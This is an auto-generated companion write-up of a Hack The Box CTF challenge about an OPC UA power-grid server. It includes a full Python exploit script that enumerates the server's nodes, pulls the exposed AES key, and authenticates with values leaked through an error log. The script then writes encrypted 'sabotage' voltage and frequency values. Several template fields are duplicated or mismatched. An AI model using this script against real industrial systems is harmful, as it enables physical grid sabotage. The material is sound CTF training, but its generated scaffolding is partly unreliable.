# Synopsis (!)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-43FC06CD5A89CBCC`
> Repository: hackthebox/business-ctf-2025
> Original path: ics/gridcryp/README.md
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/ics/gridcryp/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

Gridcryp 30th April 2025 Prepared By: r3dsh3rl0ck Challenge Author(s): r3dsh3rl0ck Difficulty: Medium

## Concept

Gridcryp 30th April 2025 Prepared By: r3dsh3rl0ck Challenge Author(s): r3dsh3rl0ck Difficulty: Medium

## Objective

Reproduce the documented solution for Synopsis (!) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Knowledge of OPC UA client operations
- Familiarity with Python and the opcua library
- Understanding of AES-128 CBC encryption and Base64 encoding
- Logical deduction for enumerating server nodes and sequencing operations

## Tools

python, pycryptodome

## Phases

### enumeration: Enumerating Nodes

Using the python-opcua library, we connect to the server and enumerate the namespaces and nodes under 0:Objects. Here’s the initial code to explore the server: This output reveals: Namespaces: Security (index 2): Contains encryption details (Cipher, Key, CipherMode, IV, Encoding). Authentication (index 3): Contains CommonName, Organization, SerialNumber (likely for authentication). Diagnostics (index 4): Contains ErrorLog (possibly for error messages). Grid (index 5): Contains Voltage, Frequency

```python
ns = cl.get_namespace_array()
sec = ns.index("Security")
aut = ns.index("Authentication")
dia = ns.index("Diagnostics")
grd = ns.index("Grid")

o = cl.get_root_node().get_child(["0:Objects"])
nd = {}

for f in o.get_children():
    fn = f.get_browse_name().Name
    if fn in ["Security", "Authentication", "Diagnostics", "Grid"]:
        for ch in f.get_children():
            cn = ch.get_browse_name().Name
            print(f"{fn} : {cn}")
            try:
                val = ch.get_value()
                nd[f"{fn}/{cn}"] = ch
            except:
                pass
```

**Expected:** output reveals: Namespaces: Security (index 2): Contains encryption details (Cipher, Key, CipherMode, IV, Encoding).

### enumeration: Enumerating Nodes (command 2)

Using the python-opcua library, we connect to the server and enumerate the namespaces and nodes under 0:Objects. Here’s the initial code to explore the server: This output reveals: Namespaces: Security (index 2): Contains encryption details (Cipher, Key, CipherMode, IV, Encoding). Authentication (index 3): Contains CommonName, Organization, SerialNumber (likely for authentication). Diagnostics (index 4): Contains ErrorLog (possibly for error messages). Grid (index 5): Contains Voltage, Frequency

```python
cipher = nd["Security/Cipher"].get_value()            
    k = nd["Security/Key"].get_value()
    cipher_mode = nd["Security/CipherMode"].get_value()  
    v = nd["Security/IV"].get_value()
    encd = nd["Security/Encoding"].get_value()

    print(f"Security: Cipher={cipher}, Key={k}, Cipher Mode={cipher_mode},  IV={v}, Enc={encd}")
```

**Expected:** output reveals: Namespaces: Security (index 2): Contains encryption details (Cipher, Key, CipherMode, IV, Encoding).

### analysis: Deducing the Authentication Mechanism

The Authentication namespace has three fields: CommonName, Organization, and SerialNumber. To proceed with our sabotage plan, we need to authenticate, but we don’t know the correct values. Let’s try writing invalid encrypted values to these fields to see the server's behavior. We use the enc function to encrypt values with AES-128 CBC and Base64-encode them: We write encrypted invalid values ("test", "test2", "test3") to the Authentication nodes: We discover that ErrorLog leaks the correct value

```python
def enc(d, k, v):
    c = AES.new(k, AES.MODE_CBC, v)
    e = c.encrypt(pad(d.encode(), 16))
    return base64.b64encode(e).decode()
```

**Expected:** [-] Authentication failed, check certificate values

### analysis: Deducing the Authentication Mechanism (command 2)

The Authentication namespace has three fields: CommonName, Organization, and SerialNumber. To proceed with our sabotage plan, we need to authenticate, but we don’t know the correct values. Let’s try writing invalid encrypted values to these fields to see the server's behavior. We use the enc function to encrypt values with AES-128 CBC and Base64-encode them: We write encrypted invalid values ("test", "test2", "test3") to the Authentication nodes: We discover that ErrorLog leaks the correct value

```python
val = enc("test", k, v)
val2 = enc("test2", k, v)
val3 = enc("test3", k, v)

cn.set_value(val)
org.set_value(val2)
sn.set_value(val3)
print("Sent invalid encrypted auth values to observe behavior")
time.sleep(2)

err = el.get_value()
print(f"Error: {err}")
```

**Expected:** [-] Authentication failed, check certificate values

### analysis: Deducing the Authentication Mechanism (command 3)

The Authentication namespace has three fields: CommonName, Organization, and SerialNumber. To proceed with our sabotage plan, we need to authenticate, but we don’t know the correct values. Let’s try writing invalid encrypted values to these fields to see the server's behavior. We use the enc function to encrypt values with AES-128 CBC and Base64-encode them: We write encrypted invalid values ("test", "test2", "test3") to the Authentication nodes: We discover that ErrorLog leaks the correct value

```python
cn_val = "GridCrypOp"
org_val = "VolnayaOrg"
sn_val = "981337"

ecn = enc(cn_val, k, v)
eorg = enc(org_val, k, v)
esn = enc(sn_val, k, v)

cn.set_value(ecn)
org.set_value(eorg)
sn.set_value(esn)
print("Sent correct auth values\n")
```

**Expected:** [-] Authentication failed, check certificate values

### analysis: Sabotaging the Grid

Now that we’re authenticated, we need to sabotage the grid by setting Voltage greater than 300 volts and Frequency greater than 100 Hz, as per our plan. These values must be encrypted and Base64-encoded as the secuirty namespace reaveals, just like the authentication values, because the server rejects unencrypted writes. We encrypt the values and write them to the Grid namespace: The server responds with: The server indicates that the log has been updated, suggesting we check the Log field in th

```python
vol = nd["Grid/Voltage"]
freq = nd["Grid/Frequency"]
fl = nd["Grid/Log"]

evol = enc("310.0", k, v)
efreq = enc("125.0", k, v)

vol.set_value(evol)
freq.set_value(efreq)
print("Sent sabotage values")
time.sleep(3)
```

### flag_recovery: Retrieving the Flag

We read the Grid/Log field to retrieve the flag:

```python
fl_val = fl.get_value()
print(f"Flag: {fl_val}")
```

### exploitation: Final Exploit Script

Here’s the complete exploit script used to solve the challenge:

```python
#!/usr/bin/python3
from opcua import Client
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
import base64
import time

def enc(d, k, v):
    c = AES.new(k, AES.MODE_CBC, v)
    e = c.encrypt(pad(d.encode(), 16))
    return base64.b64encode(e).decode()

cl = Client("opc.tcp://localhost:4840")

try:
    cl.connect()
    print("Connected")

    # Enumeration
    
    ns = cl.get_namespace_array()
    sec = ns.index("Security")
    aut = ns.index("Authentication")
    dia = ns.index("Diagnostics")
    grd = ns.index("Grid")

    o = cl.get_root_node().get_child(["0:Objects"])
    nd = {}

    for f in o.get_children():
        fn = f.get_browse_name().Name
        if fn in ["Security", "Authentication", "Diagnostics", "Grid"]:
            for ch in f.get_children():
                cn = ch.get_browse_name().Name
                print(f"{fn} : {cn}")
                try:
                    val = ch.get_value()
                    nd[f"{fn}/{cn}"] = ch
                except:
                    pass
                
    # Values of the secuirty namespace
    
    cipher = nd["Security/Cipher"].get_value()            
    k = nd["Security/Key"].get_value()
    cipher_mode = nd["Security/CipherMode"].get_value()  
    v = nd["Security/IV"].get_value()
    encd = nd["Security/Encoding"].get_value()

    print(f"Security: Cipher={cipher}, Key={k}, Cipher Mode={cipher_mode},  IV={v}, Enc={encd}")
    
    # Authenticate with the certificate

    el = nd["Diagnostics/ErrorLog"]
    cn = nd["Authentication/CommonName"]
    org = nd["Authentication/Organization"]
    sn = nd["Authentication/SerialNumber"]

    cn.set_value(f"{enc('test', k, v)}")
    org.set_value(f"{enc('test', k, v)}")
    sn.set_value(f"{enc('test', k, v)}")
    print("Sent invalid encrypted auth values to observe behavior")
    time.sleep(2)

    # Take the correct values from the server's output

    err = el.get_value()
    
    print(f"Error: {err}")

    cn_val = "GridCrypOp"
    org_val = "VolnayaOrg"
    sn_val = "981337"

    ecn = enc(cn_val, k, v)
    eorg = enc(org_val, k, v)
    esn = enc(sn_val, k, v)

    cn.set_value(ecn)
    org.set_value(eorg)
    sn.set_value(esn)
    print("Sent correct auth values\n")
    
    # Grid values
    
    time.sleep(2)

    vol = nd["Grid/Voltage"]
    freq = nd["Grid/Frequency"]
    fl = nd["Grid/Log"]

    evol = enc("310", k, v)
    efreq = enc("115", k, v)

    vol.set_value(evol)
    freq.set_value(efreq)
    print("Sent sabotage values")
    time.sleep(3)

    fl_val = fl.get_value()
    print(f"Flag: {fl_val}")

except Exception as e:
    print(f"Err: {e}")
finally:
    try:
        cl.disconnect()
    except:
        pass
    print("Disconnected")
```

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `ics/gridcryp/README.md`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/ics/gridcryp/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
